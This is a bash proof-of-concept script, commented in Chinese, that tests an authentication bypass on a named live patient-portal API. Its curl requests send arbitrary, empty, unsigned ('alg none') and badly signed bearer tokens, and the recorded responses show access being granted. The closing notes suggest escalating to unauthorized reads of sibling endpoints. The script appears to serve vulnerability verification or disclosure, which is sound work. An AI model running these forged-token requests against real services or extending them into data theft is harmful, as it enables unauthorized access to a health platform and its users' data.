# Medisafe web 患者门户 /api/user/email-preferences
# 认证只校验 Authorization 头是否存在，不校验 token 内容

BASE=https://web.medisafe.com

echo '== 1) 基线：无凭据 =='
curl -sk --noproxy '*' -D - -o /dev/null "$BASE/api/user/email-preferences"
# HTTP/1.1 401 Unauthorized
# {"error":"No credentials sent"}

echo '== 2) 仅携带任意 Authorization 头 =='
curl -sk --noproxy '*' -D - -H 'Authorization: Bearer abc' \
  "$BASE/api/user/email-preferences"
# HTTP/1.1 200 OK
# {"result":false}

echo '== 2b) 等价变体（内容同样不被校验） =='
curl -sk --noproxy '*' -H 'Authorization: Bearer ' "$BASE/api/user/email-preferences"
curl -sk --noproxy '*' -H 'Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxIn0.' \
  "$BASE/api/user/email-preferences"
curl -sk --noproxy '*' -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.badsignature' \
  "$BASE/api/user/email-preferences"

echo '== 3) 负控：同一头在 sync 控制器仍被拒（绕过仅限 email-preferences） =='
curl -sk --noproxy '*' -D - -H 'Authorization: Bearer abc' \
  "$BASE/api/sync/0/9999999999999?id=1"
# HTTP/1.1 401 Unauthorized
# {"error":"Unauthorized"}

# 判定：
#   无头 401 {"error":"No credentials sent"}  +  任意头 200 {"result":false}
#   => 认证判定为“头存在性”而非“token 有效性”
#
# 影响边界：
#   email-preferences 只返回布尔 result（邮件偏好是否已设置），不含 PII。
#   若存在结构相同、返回对象/数组的兄弟控制器，可升级为越权读。